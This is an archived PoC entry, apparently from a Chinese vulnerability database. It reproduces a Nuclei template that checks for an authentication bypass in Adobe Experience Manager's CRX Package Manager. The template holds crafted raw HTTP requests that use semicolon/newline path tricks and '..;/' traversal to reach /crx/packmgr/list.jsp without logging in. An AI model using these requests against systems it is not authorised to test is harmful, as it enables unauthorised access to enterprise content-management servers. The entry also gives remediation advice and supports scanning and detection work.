---
title: 'aem-crx-bypass: AEM Package Manager - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: adobe
product: aem crx bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-crx-bypass.yaml
biupoc_url: https://poc.biu.life/ti/R95l7b5LaCQ5tx-dJwyw1RSinwuwc9dpzlrtADBlL8uLGdan-m-R317bn7NYjdbn_TqNERh6R22uM3hrM2GcYo2mumqHKYQ5uLxuWYCh
references:
- https://labs.detectify.com/writeups/undocumented-authentication-bypass-issue-in-aem-package-manager-blog-updated/
- https://www.securityweek.com/authentication-bypass-adobe-experience-manager-impacts-large-organizations/
- https://www.infosecurity-magazine.com/news/zero-day-exploit-found-in-adobe/
- https://github.com/shinesolutions/puppet-aem-resources/issues/104
- https://labs.detectify.com/2021/06/28/aem-crx-bypass-0day-control-over-some-enterprise-aem-crx-package-manager/
- https://www.tarlogic.com/blog/pentesting-adobe-experience-manager-aem-applications/
- https://heimdalsecurity.com/blog/adobe-zero-day-exploit-rce-threat/
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
---

# aem-crx-bypass: AEM Package Manager - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R95l7b5LaCQ5tx-dJwyw1RSinwuwc9dpzlrtADBlL8uLGdan-m-R317bn7NYjdbn_TqNERh6R22uM3hrM2GcYo2mumqHKYQ5uLxuWYCh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：aem crx bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Experience Manager Package Manager is susceptible to a hard to exploit authentication bypass issue. This issue only potentially impacts AEM on-premise or AEM as a Managed Service if default security configurations are removed.

## PoC

```yaml
id: aem-crx-bypass

info:
  name: AEM Package Manager - Authentication Bypass
  author: dhiyaneshDK
  severity: critical
  description: Adobe Experience Manager Package Manager is susceptible to a hard to exploit authentication bypass issue. This issue only potentially impacts AEM on-premise or AEM as a Managed Service if default security configurations are removed.
  remediation: "Adobe recommends AEM customers review access controls for the CRX package manager path: /etc/packages."
  reference:
    - https://labs.detectify.com/2021/06/28/aem-crx-bypass-0day-control-over-some-enterprise-aem-crx-package-manager/
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    vendor: adobe
    product: experience_manager
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,adobe,misconfig,vuln

http:
  - raw:
      - |
        GET /crx/packmgr/list.jsp;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0aa.css?_dc=1615863080856&_charset_=utf-8&includeVersions=true HTTP/1.1
        Host: {{Hostname}}
        Referer: {{BaseURL}}
        Accept-Encoding: gzip, deflate
      - |
        GET /content/..;/crx/packmgr/list.jsp;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0a;%0aa.css?_dc=1615863080856&_charset_=utf-8&includeVersions=true HTTP/1.1
        Host: {{Hostname}}
        Referer: {{BaseURL}}
        Accept-Encoding: gzip, deflate

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'buildCount'
          - 'downloadName'
          - 'acHandling'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b58981cb573aa1e89d54d7fbc0e605271711f4eff65cef465aee34a3231440be0221008aa78cc7a8f4ed58a94d1612527533733590f27df31b8f713c240d0f5992df3a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-crx-bypass-aem-package-manager-authentication-bypass.yaml`](../../pocs/2025/2025_aem-crx-bypass-aem-package-manager-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-crx-bypass.yaml
- https://labs.detectify.com/writeups/undocumented-authentication-bypass-issue-in-aem-package-manager-blog-updated/
- https://www.securityweek.com/authentication-bypass-adobe-experience-manager-impacts-large-organizations/
- https://www.infosecurity-magazine.com/news/zero-day-exploit-found-in-adobe/
- https://github.com/shinesolutions/puppet-aem-resources/issues/104
- https://labs.detectify.com/2021/06/28/aem-crx-bypass-0day-control-over-some-enterprise-aem-crx-package-manager/
- https://www.tarlogic.com/blog/pentesting-adobe-experience-manager-aem-applications/
- https://heimdalsecurity.com/blog/adobe-zero-day-exploit-rce-threat/
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
